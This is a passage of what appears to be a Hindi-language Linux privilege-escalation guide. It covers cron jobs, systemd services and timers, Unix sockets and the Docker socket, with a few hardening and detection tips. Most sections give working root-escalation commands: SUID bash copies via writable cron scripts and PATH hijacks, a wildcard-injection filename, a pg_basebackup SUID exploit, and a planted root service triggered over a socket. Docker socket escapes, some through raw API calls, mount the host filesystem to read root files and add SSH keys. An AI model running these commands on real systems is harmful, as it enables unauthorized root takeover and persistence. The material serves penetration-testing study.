- लोकलहोस्ट पर बाइंड करें और फ़ायरवॉल/VPN के ज़रिए पहुँच को अतिरिक्त रूप से प्रतिबंधित करें; पासवर्ड दोबारा इस्तेमाल न करें
- यूनिट फ़ाइलों में सीक्रेट एम्बेड करने से बचें; सीक्रेट स्टोर या केवल-रूट के लिए उपलब्ध EnvironmentFile का उपयोग करें
- मांग पर चलाए जाने वाले जॉब के लिए ऑडिट/लॉगिंग सक्षम करें

जाँचें कि क्या कोई शेड्यूल किया गया जॉब असुरक्षित है। शायद आप रूट द्वारा चलाई जाने वाली स्क्रिप्ट का फ़ायदा उठा सकें (वाइल्डकार्ड की कमज़ोरी? क्या आप उन फ़ाइलों को संशोधित कर सकते हैं जिनका उपयोग रूट करता है? सिमलिंक इस्तेमाल करें? उस डायरेक्टरी में विशेष फ़ाइलें बनाएँ जिसका उपयोग रूट करता है?)।

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

यदि `run-parts` का उपयोग किया जाता है, तो जाँचें कि वास्तव में कौन-से नाम चलेंगे:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

इससे गलत सकारात्मक नतीजे नहीं मिलेंगे। लिखने योग्य आवधिक डायरेक्टरी तभी उपयोगी है, जब आपकी पेलोड फ़ाइल का नाम स्थानीय `run-parts` नियमों से मेल खाता हो।

### <span class="translation-source-anchor" id="cron-path"></span>Cron पथ

उदाहरण के लिए, _/etc/crontab_ के अंदर आपको PATH मिल सकता है: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_ध्यान दें कि "user" उपयोगकर्ता को /home/user में लिखने की अनुमति है_)

अगर इस crontab में root उपयोगकर्ता पाथ सेट किए बिना कोई कमांड या स्क्रिप्ट चलाने की कोशिश करता है। उदाहरण के लिए: _\* \* \* \* root overwrite.sh_\
तो, आप इसका इस्तेमाल करके root shell प्राप्त कर सकते हैं:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>वाइल्डकार्ड वाली स्क्रिप्ट का उपयोग करने वाला Cron (वाइल्डकार्ड इंजेक्शन)

यदि कोई स्क्रिप्ट रूट के रूप में निष्पादित होती है और किसी कमांड के भीतर “\*” मौजूद है, तो आप इसका फायदा उठाकर अप्रत्याशित काम कर सकते हैं (जैसे प्रिविलेज एस्केलेशन)। उदाहरण:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**यदि वाइल्डकार्ड से पहले कोई पथ हो, जैसे** _**/some/path/\***_ **, तो यह असुरक्षित नहीं है (यहाँ तक कि** _./\*_ **भी नहीं)।**

वाइल्डकार्ड का फायदा उठाने की और तरकीबों के लिए यह पेज पढ़ें:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Cron लॉग पार्सर में Bash अंकगणितीय विस्तार इंजेक्शन

Bash अंकगणित अविश्वसनीय टेक्स्ट को एक एक्सप्रेशन के रूप में समझ सकता है। प्रभावित Bash संदर्भों में, उस एक्सप्रेशन के भीतर ऐरे सबस्क्रिप्ट किसी कमांड सब्स्टिट्यूशन का मूल्यांकन कर सकता है। अगर कोई विशेषाधिकार-प्राप्त cron/parser हमलावर-नियंत्रित लॉग टेक्स्ट को ऐसी अंकगणितीय तुलना में रखता है, तो सब्स्टिट्यूशन parser की पहचान के साथ चल सकता है।<sup>[[22]](#references)</sup> यह सटीक Bash एक्सप्रेशन और संस्करण पर निर्भर करता है; विस्तारित वेरिएबल में अकेली `$(...)0` स्ट्रिंग अपने आप में, दोबारा मूल्यांकन का भरोसेमंद प्रदर्शन नहीं है।

इनपुट फ़ाइल मेटाडेटा या उपयोगकर्ता-लिखने योग्य स्थान से पढ़े गए किसी अन्य फ़ील्ड से भी आ सकता है। उदाहरण के लिए, कोई विशेषाधिकार-प्राप्त क्लीनअप स्क्रिप्ट जो इमेज का `Producer` टैग पढ़ती है और उसकी तुलना `[[ "$producer" -eq "expected" ]]` से करती है, अंकगणितीय तुलना करती है, भले ही वेरिएबल को उद्धरण चिह्नों में रखा गया हो। निर्धारित करें कि शेड्यूल किया गया कार्य किस पहचान से चलता है, कौन-सी फ़ाइलें टैग दे सकती हैं, तुलना से पहले कौन-से रूपांतरण होते हैं और Bash का सटीक व्यवहार क्या है। टेक्स्ट लेबल के लिए स्ट्रिंग तुलना का उपयोग करें; संख्याओं के लिए, अंकगणित करने से पहले इनपुट को दशमलव अंकों के रूप में सत्यापित करें। देखें [Bash अंकगणित के नियम](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html)।

- आम असुरक्षित पैटर्न:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- ऐरे-सबस्क्रिप्ट तंत्र की सुरक्षित स्थानीय व्यवहार जाँच (कोई विशेषाधिकार-प्राप्त प्रक्रिया या फ़ाइल परिवर्तन नहीं):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

असल में शेड्यूल की गई स्क्रिप्ट और वह शाब्दिक इनपुट पाथ पता करें जिसे यह खोलती है। भले ही लॉग फ़ाइल स्वयं लिखने योग्य न हो, उसके ऐसे पैरेंट में लिखने और वहाँ से गुजरने की अनुमति रखने वाला उपयोगकर्ता, जिसमें sticky बिट न हो, उसकी डायरेक्टरी एंट्री बदल सकता है; `namei -l` इन अनुमतियों में अंतर समझने में मदद करता है। कोई अलग लिखने योग्य लॉग पाथ, अपठनीय शेड्यूलर, या ऐसा पार्सर जो उस फ़ील्ड का Bash अंकगणित के रूप में कभी मूल्यांकन ही न करे, इस पाथ के अस्तित्व को साबित नहीं करता।

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Cron स्क्रिप्ट को ओवरराइट करना और सिमलिंक

अगर आप **रूट द्वारा निष्पादित क्रॉन स्क्रिप्ट में बदलाव कर सकते हैं** , तो बहुत आसानी से शेल प्राप्त कर सकते हैं:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

अगर रूट द्वारा निष्पादित स्क्रिप्ट **ऐसी डायरेक्टरी का उपयोग करती है जिस पर आपका पूरा नियंत्रण है**, तो शायद उस फ़ोल्डर को हटाकर **किसी दूसरी डायरेक्टरी की ओर इशारा करने वाला सिमलिंक फ़ोल्डर बनाना** उपयोगी हो सकता है, जिसमें आपकी नियंत्रित स्क्रिप्ट हो

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>सिमलिंक की जाँच और अधिक सुरक्षित फ़ाइल प्रबंधन

विशेषाधिकार-प्राप्त स्क्रिप्ट/बाइनरी की समीक्षा करते समय, जो पाथ के ज़रिए फ़ाइलें पढ़ती या लिखती हैं, जाँचें कि लिंक कैसे संभाले जाते हैं:

- `stat()` सिमलिंक का अनुसरण करता है और लक्ष्य का मेटाडेटा लौटाता है।
- `lstat()` स्वयं लिंक का मेटाडेटा लौटाता है।
- `readlink -f` और `namei -l` अंतिम लक्ष्य का पता लगाने और पाथ के प्रत्येक घटक की अनुमतियाँ दिखाने में मदद करते हैं।

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

डिफ़ेंडर/डेवलपर सिमलिंक की चालों से बचने के लिए इन अधिक सुरक्षित तरीकों का उपयोग कर सकते हैं:

- `O_EXCL` के साथ `O_CREAT`: अगर पाथ पहले से मौजूद हो, तो विफल हो जाए (हमलावर द्वारा पहले से बनाए गए लिंक/फ़ाइलों को रोकता है)।
- `openat()`: किसी विश्वसनीय डायरेक्टरी फ़ाइल डिस्क्रिप्टर के सापेक्ष काम करें।
- `mkstemp()`: सुरक्षित अनुमतियों के साथ अस्थायी फ़ाइलें एटॉमिक रूप से बनाएँ।

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>लिखने योग्य पेलोड वाली कस्टम-साइन की गई क्रॉन बाइनरी
जो सामान्य उपयोगकर्ता रूट क्रॉन जॉब द्वारा चलाए जाने वाली सटीक बाइनरी में लिख सकता है, वह विशेषाधिकार सीमा पार कर सकता है; लेकिन कस्टम सिग्नेचर जाँच बिना हस्ताक्षर वाले प्रतिस्थापन को अस्वीकार कर सकती है। दस्तावेज़ीकृत मामले में, रूट के स्वामित्व वाली ELF का मोड `0760` था, जिससे उसके ग्रुप का सदस्य उसमें लिख सकता था और रूट स्वामी उसे निष्पादित कर सकता था। प्रक्रिया के एक दिखाई देने वाले ट्रेस में दिखा कि जॉब द्वारा बाइनरी चलाने से पहले `objcopy` ने `.text_sig` निकाला; पूरा सत्यापनकर्ता स्क्रिप्ट पढ़ने योग्य नहीं था।<sup>[[2]](#references)</sup>

सफल प्रतिस्थापन को ELF साइनर का उपयोग करके लीक हुई निजी साइनिंग सामग्री से हस्ताक्षरित किया गया था। इसके [फ़ॉर्मैट दस्तावेज़](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) में निष्पादन योग्य फ़ाइल के `.text` से प्राप्त सिग्नेचर सेक्शन का वर्णन है। सिर्फ़ `.text_sig` में प्रमाणपत्र या उससे मेल खाने वाली स्ट्रिंग जोड़ने से यह साबित नहीं होता कि अदृश्य सत्यापनकर्ता उसे स्वीकार करेगा। यह निष्कर्ष निकालने से पहले कि लिखने योग्य हस्ताक्षरित बाइनरी का दुरुपयोग किया जा सकता है, निर्धारित वास्तविक पाथ, प्रभावी लिखने की पहुँच, रूट द्वारा चलाया जाना और सत्यापनकर्ता की नीति जाँचें। सिर्फ़ `.text_sig` सेक्शन समीक्षा के लिए एक संकेत है।

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>बार-बार चलने वाले क्रॉन जॉब

हर 1, 2 या 5 मिनट में चलने वाली प्रक्रियाओं को खोजने के लिए आप प्रक्रियाओं की निगरानी कर सकते हैं। शायद आप इसका फ़ायदा उठाकर विशेषाधिकार बढ़ा सकें।

उदाहरण के लिए, **1 मिनट तक हर 0.1 सेकंड में निगरानी करने**, **कम बार निष्पादित कमांडों को ऊपर क्रमबद्ध करने** और सबसे ज़्यादा निष्पादित कमांडों को हटाने के लिए, आप यह कर सकते हैं:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

[**pspy**](https://github.com/DominicBreuker/pspy/releases) **का भी उपयोग कर सकते हैं** (यह शुरू होने वाली हर प्रक्रिया की निगरानी करके उसे सूचीबद्ध करेगा)।

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>हमलावर द्वारा निर्धारित मोड बिट्स को सुरक्षित रखने वाले रूट बैकअप (pg_basebackup)

यदि रूट के स्वामित्व वाला कोई क्रॉन, ऐसे डेटाबेस डायरेक्टरी पर `pg_basebackup` (या कोई भी रिकर्सिव कॉपी) चलाता है जिसमें आप लिख सकते हैं, तो आप एक **SUID/SGID बाइनरी** रख सकते हैं, जिसे बैकअप आउटपुट में वही मोड बिट्स रखते हुए **root:root** के स्वामित्व में दोबारा कॉपी किया जाएगा।<sup>[[26]](#references)</sup>

सामान्य खोज प्रक्रिया (कम विशेषाधिकार वाले DB उपयोगकर्ता के रूप में):
- हर मिनट `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/` जैसी कोई चीज़ चलाने वाले रूट क्रॉन का पता लगाने के लिए `pspy` का उपयोग करें।
- पुष्टि करें कि सोर्स क्लस्टर (जैसे, `/var/lib/postgresql/14/main`) में आप लिख सकते हैं और जॉब के बाद डेस्टिनेशन (`/opt/backups/current`) का स्वामी रूट बन जाता है।

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

यह इसलिए काम करता है क्योंकि `pg_basebackup` क्लस्टर की कॉपी बनाते समय फ़ाइल मोड बिट्स को सुरक्षित रखता है; रूट द्वारा चलाए जाने पर डेस्टिनेशन की फ़ाइलों को **रूट का स्वामित्व + हमलावर द्वारा चुने गए SUID/SGID** मिलते हैं। ऐसा कोई भी समान विशेषाधिकार-युक्त बैकअप/कॉपी रूटीन जो अनुमतियाँ बनाए रखता है और निष्पादन योग्य स्थान पर लिखता है, असुरक्षित है।

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>अदृश्य क्रॉन जॉब

टिप्पणी के बाद **कैरिज रिटर्न डालकर** (न्यूलाइन वर्ण के बिना) क्रॉन जॉब बनाना संभव है, और क्रॉन जॉब काम करेगा। उदाहरण (कैरिज रिटर्न वर्ण पर ध्यान दें):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

इस तरह की छिपी हुई प्रविष्टि का पता लगाने के लिए, क्रॉन फ़ाइलों को ऐसे टूल से जाँचें जो कंट्रोल वर्ण दिखाते हैं:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>सेवाएँ

### <span class="translation-source-anchor" id="writable-service-files"></span>लिखने योग्य _.service_ फ़ाइलें

जाँचें कि क्या आप कोई `.service` फ़ाइल लिख सकते हैं; अगर हाँ, तो आप इसे **संशोधित कर सकते हैं** ताकि सेवा **शुरू** होने पर यह आपका **बैकडोर** **चलाए** , **दोबारा शुरू** या **बंद** किए जाने पर (शायद आपको मशीन रीबूट होने तक इंतज़ार करना पड़े)।\
उदाहरण के लिए, अपनी बैकडोर को .service फ़ाइल में **`ExecStart=/tmp/script.sh`** के साथ बनाएँ

### <span class="translation-source-anchor" id="writable-service-binaries"></span>लिखने योग्य सेवा बाइनरी

ध्यान रखें कि यदि आपके पास **सेवाओं द्वारा निष्पादित की जाने वाली बाइनरी पर लिखने की अनुमति** है, तो आप उन्हें बैकडोर से बदल सकते हैं, ताकि सेवाएँ दोबारा निष्पादित होने पर बैकडोर चलें।

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>systemd PATH - रिलेटिव पाथ

आप **systemd** द्वारा उपयोग किया जाने वाला PATH यहाँ देख सकते हैं:

```bash
systemctl show-environment
```

यदि आपको पता चलता है कि आप पाथ के किसी भी फ़ोल्डर में **लिख** सकते हैं, तो आप **विशेषाधिकार बढ़ा** सकते हैं। आपको सेवा कॉन्फ़िगरेशन फ़ाइलों में उपयोग किए गए **रिलेटिव पाथ** खोजने होंगे, जैसे:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

फिर, जिस systemd PATH फ़ोल्डर में आप लिख सकते हैं, उसके अंदर **रिलेटिव पाथ वाली बाइनरी के समान नाम** का एक **निष्पादन योग्य** बनाएँ, और जब सेवा से कमज़ोर कार्रवाई (**शुरू**, **बंद**, **रीलोड**) निष्पादित करने को कहा जाए, तो आपका **बैकडोर चलाया जाएगा** (आमतौर पर कम विशेषाधिकार वाले उपयोगकर्ता सेवाएँ शुरू/बंद नहीं कर सकते, लेकिन जाँचें कि क्या आप `sudo -l` का उपयोग कर सकते हैं)।

**`man systemd.service` में सेवाओं के बारे में और जानें।**

## <span class="translation-source-anchor" id="timers"></span>**टाइमर**

**टाइमर** systemd यूनिट फ़ाइलें हैं जिनके नाम का अंत `**.timer**` से होता है और जो `**.service**` फ़ाइलों या घटनाओं को नियंत्रित करती हैं। **टाइमर** को क्रॉन के विकल्प के रूप में इस्तेमाल किया जा सकता है, क्योंकि इनमें कैलेंडर-समय और मोनोटोनिक समय की घटनाओं के लिए अंतर्निहित समर्थन होता है और इन्हें एसिंक्रोनस रूप से चलाया जा सकता है।

आप सभी टाइमर की सूची इस कमांड से देख सकते हैं:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>लिखने योग्य टाइमर

यदि आप किसी टाइमर को संशोधित कर सकते हैं, तो आप उससे systemd.unit की कुछ इकाइयाँ निष्पादित करवा सकते हैं (जैसे कोई `.service` या `.target`)

```bash
Unit=backdoor.service
```

दस्तावेज़ में आप पढ़ सकते हैं कि यूनिट क्या है:

> इस टाइमर के समाप्त होने पर सक्रिय की जाने वाली यूनिट। तर्क एक यूनिट का नाम होता है, जिसका प्रत्यय ".timer" नहीं होता। यदि निर्दिष्ट न किया जाए, तो यह मान ऐसी सेवा पर डिफ़ॉल्ट होता है जिसका नाम टाइमर यूनिट के नाम जैसा ही होता है, बस प्रत्यय अलग होता है। (ऊपर देखें।) यह अनुशंसित है कि सक्रिय की जाने वाली यूनिट और टाइमर यूनिट का नाम प्रत्यय को छोड़कर एक जैसा हो।

इसलिए, इस अनुमति का दुरुपयोग करने के लिए आपको यह करना होगा:

- ऐसी कोई systemd यूनिट (जैसे `.service`) ढूँढ़ें जो **लिखने योग्य बाइनरी निष्पादित कर रही हो**
- ऐसी कोई systemd यूनिट ढूँढ़ें जो **सापेक्ष पथ निष्पादित कर रही हो** और आपको **systemd PATH** पर **लिखने के विशेषाधिकार** हों (ताकि उस निष्पादन योग्य का रूप धारण किया जा सके)

**`man systemd.timer` से टाइमर के बारे में और जानें।**

### <span class="translation-source-anchor" id="enabling-timer"></span>**टाइमर सक्षम करना**

टाइमर सक्षम करने के लिए आपके पास रूट विशेषाधिकार होने चाहिए और यह निष्पादित करें:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

ध्यान दें, **टाइमर** को `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer` पर इसकी सिमलिंक बनाकर **सक्रिय** किया जाता है

## <span class="translation-source-anchor" id="sockets"></span>सॉकेट

यूनिक्स डोमेन सॉकेट (UDS), क्लाइंट-सर्वर मॉडल में एक ही या अलग-अलग मशीनों पर **प्रक्रियाओं के बीच संचार** संभव बनाते हैं। ये कंप्यूटरों के बीच संचार के लिए मानक यूनिक्स डिस्क्रिप्टर फ़ाइलों का उपयोग करते हैं और इन्हें `.socket` फ़ाइलों के माध्यम से सेट अप किया जाता है।<sup>[[14]](#references)</sup>

सॉकेट को `.socket` फ़ाइलों के ज़रिए कॉन्फ़िगर किया जा सकता है।

**`man systemd.socket` से सॉकेट के बारे में और जानें।** इस फ़ाइल में कई दिलचस्प पैरामीटर कॉन्फ़िगर किए जा सकते हैं:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: ये विकल्प अलग-अलग हैं, लेकिन इनका सार यह **बताता है कि सॉकेट कहाँ सुनने वाला है** (AF_UNIX सॉकेट फ़ाइल का पथ, सुनने के लिए IPv4/6 और/या पोर्ट नंबर आदि)
- `Accept`: यह बूलियन तर्क लेता है। यदि **true** हो, तो हर आने वाले कनेक्शन के लिए **एक सेवा इंस्टेंस शुरू किया जाता है** और उसे केवल कनेक्शन सॉकेट दिया जाता है। यदि **false** हो, तो सभी सुनने वाले सॉकेट स्वयं **शुरू की गई सेवा यूनिट को दिए जाते हैं**, और सभी कनेक्शनों के लिए केवल एक सेवा यूनिट शुरू की जाती है। डेटाग्राम सॉकेट और FIFO के लिए इस मान को अनदेखा किया जाता है, जहाँ एक ही सेवा यूनिट बिना शर्त आने वाले सभी ट्रैफ़िक को संभालती है। **डिफ़ॉल्ट false है**। प्रदर्शन संबंधी कारणों से, नए डेमन केवल ऐसे तरीके से लिखने की अनुशंसा की जाती है जो `Accept=no` के अनुकूल हो।
- `ExecStartPre`, `ExecStartPost`: ये एक या अधिक कमांड लाइनें लेते हैं, जिन्हें सुनने वाले **सॉकेट**/FIFO **बनाए** और बाइंड किए जाने से क्रमशः **पहले** या **बाद** निष्पादित किया जाता है। कमांड लाइन का पहला टोकन एक पूर्ण पथ वाली फ़ाइल का नाम होना चाहिए, जिसके बाद प्रक्रिया के तर्क आते हैं।
- `ExecStopPre`, `ExecStopPost`: अतिरिक्त **कमांड** , जिन्हें **पहले निष्पादित किया जाता है** या **बाद में** सुनने वाले **सॉकेट**/FIFOs बंद **करने** और हटाने से पहले या बाद में क्रमशः निष्पादित किया जाता है।
- `Service`: आने वाले **ट्रैफ़िक** पर **सक्रिय करने के लिए** **सेवा** यूनिट का नाम निर्दिष्ट करता है। यह सेटिंग केवल Accept=no वाले सॉकेट के लिए अनुमत है। इसका डिफ़ॉल्ट नाम वही सेवा है जिसका नाम सॉकेट के नाम के समान होता है (अंतिम प्रत्यय को बदलकर)। अधिकतर मामलों में, इस विकल्प का उपयोग करना आवश्यक नहीं होना चाहिए।

### <span class="translation-source-anchor" id="writable-socket-files"></span>लिखने योग्य .socket फ़ाइलें

अगर आपको कोई **लिखने योग्य** `.socket` फ़ाइल मिलती है, तो आप `[Socket]` सेक्शन की शुरुआत में कुछ ऐसा **जोड़** सकते हैं: `ExecStartPre=/home/kali/sys/backdoor` और सॉकेट बनने से पहले बैकडोर निष्पादित हो जाएगा। इसलिए, आपको **संभवतः मशीन के रीबूट होने तक प्रतीक्षा करनी होगी।**\
_ध्यान दें कि सिस्टम में वही सॉकेट फ़ाइल कॉन्फ़िगरेशन इस्तेमाल होना चाहिए, अन्यथा बैकडोर निष्पादित नहीं होगा_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>सॉकेट सक्रियण + लिखने योग्य यूनिट पथ (गुम सेवा बनाएं)

एक और गंभीर प्रभाव वाली गलत कॉन्फ़िगरेशन यह है:

- `Accept=no` वाली सॉकेट यूनिट और `Service=<name>.service`
- संदर्भित सेवा यूनिट मौजूद नहीं है
- हमलावर `/etc/systemd/system` (या किसी अन्य यूनिट खोज पथ) में लिख सकता है

ऐसी स्थिति में, हमलावर `<name>.service` बना सकता है, फिर सॉकेट पर ट्रैफ़िक भेज सकता है, ताकि systemd नई सेवा को root के रूप में लोड करके निष्पादित करे।

त्वरित प्रक्रिया:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>लिखने योग्य सॉकेट

अगर आप **कोई भी लिखने योग्य सॉकेट पहचानते हैं** (_यहाँ हम Unix Sockets की बात कर रहे हैं, कॉन्फ़िगरेशन वाली `.socket` फ़ाइलों की नहीं_), तो **आप उस सॉकेट के साथ संचार कर सकते हैं** और संभवतः किसी भेद्यता का फायदा उठा सकते हैं।

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Unix सॉकेट की गणना करें

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>रॉ कनेक्शन

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**एक्सप्लॉइटेशन का उदाहरण:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>HTTP सॉकेट

ध्यान दें कि कुछ **सॉकेट HTTP अनुरोधों के लिए सुन रहे हो सकते हैं** (_मेरा मतलब .socket फ़ाइलों से नहीं, बल्कि उन फ़ाइलों से है जो Unix सॉकेट के रूप में काम करती हैं_)। आप इसे इस तरह जाँच सकते हैं:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

अगर सॉकेट HTTP अनुरोध का **जवाब देता है** , तो आप उससे **संचार** कर सकते हैं और संभवतः किसी **भेद्यता का फायदा उठा** सकते हैं।

### <span class="translation-source-anchor" id="writable-docker-socket"></span>लिखने योग्य Docker सॉकेट

Docker सॉकेट, जो अक्सर `/var/run/docker.sock` पर मिलता है, एक महत्वपूर्ण फ़ाइल है जिसे सुरक्षित रखा जाना चाहिए। डिफ़ॉल्ट रूप से, इसे `root` उपयोगकर्ता और `docker` समूह के सदस्य लिख सकते हैं। इस सॉकेट पर लेखन पहुँच होने से विशेषाधिकार बढ़ सकते हैं। यहाँ बताया गया है कि यह कैसे किया जा सकता है और Docker CLI उपलब्ध न होने पर कौन-से वैकल्पिक तरीके अपनाए जा सकते हैं।

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Docker CLI के साथ विशेषाधिकार बढ़ाना**

यदि आपके पास Docker सॉकेट पर लेखन पहुँच है, तो आप निम्न कमांड का उपयोग करके विशेषाधिकार बढ़ा सकते हैं:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

इन कमांड से आप होस्ट के फ़ाइल सिस्टम तक रूट-स्तरीय पहुँच वाला कंटेनर चला सकते हैं।

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**सीधे Docker API का उपयोग करना**

ऐसी स्थिति में जब Docker CLI उपलब्ध न हो, तब भी Unix सॉकेट पर सीधे HTTP का उपयोग करके Docker सॉकेट का दुरुपयोग किया जा सकता है। सबसे विश्वसनीय तरीका यह है:

- होस्ट के रूट को बाइंड-माउंट करके लंबे समय तक चलने वाला सहायक कंटेनर बनाएँ
- इसे शुरू करें
- उस सहायक कंटेनर के भीतर एक `exec` इंस्टेंस बनाएँ
- `exec` इंस्टेंस शुरू करें और API के ज़रिए उसका आउटपुट पढ़ें

**Docker इमेज की सूची बनाएँ**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**सहायक कंटेनर बनाएँ और शुरू करें**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**एक exec इंस्टेंस बनाएँ**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**exec इंस्टेंस शुरू करें और आउटपुट पढ़ें**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

यह तरीका आम तौर पर `attach` को `socat` या `nc -U` के साथ मैन्युअल रूप से चलाने की कोशिश से ज़्यादा भरोसेमंद होता है। `/:/host` के साथ सहायक कंटेनर बना लेने के बाद, आप `exec` के अतिरिक्त इंस्टेंस का उपयोग करके `/host/root/...` जैसी फ़ाइलें पढ़ सकते हैं, `/host/root/.ssh` के अंतर्गत SSH कुंजियाँ जोड़ सकते हैं, या होस्ट की स्टार्टअप फ़ाइलों में बदलाव कर सकते हैं।

### <span class="translation-source-anchor" id="others"></span>अन्य

ध्यान दें कि यदि आपके पास Docker सॉकेट पर लेखन की अनुमति इसलिए है क्योंकि आप **`docker` समूह के सदस्य हैं** , तो आपके पास [**विशेषाधिकार बढ़ाने के और भी तरीके**](../../user-information/interesting-groups-linux-pe/index.html#docker-group) हैं। यदि [**docker API किसी पोर्ट पर सुन रहा है, तो आप उससे भी समझौता कर सकते हैं** ](../../../network-services-pentesting/2375-pentesting-docker.md#compromising)।

कंटेनरों से बाहर निकलने या विशेषाधिकार बढ़ाने के लिए कंटेनर रनटाइम का दुरुपयोग करने के **और तरीके** यहाँ देखें:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Containerd (ctr) विशेषाधिकार वृद्धि

यदि आपको पता चलता है कि आप **`ctr`** कमांड का उपयोग कर सकते हैं, तो अगला पृष्ठ पढ़ें, क्योंकि **आप विशेषाधिकार बढ़ाने के लिए इसका दुरुपयोग कर सकते हैं**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>**RunC** विशेषाधिकार वृद्धि

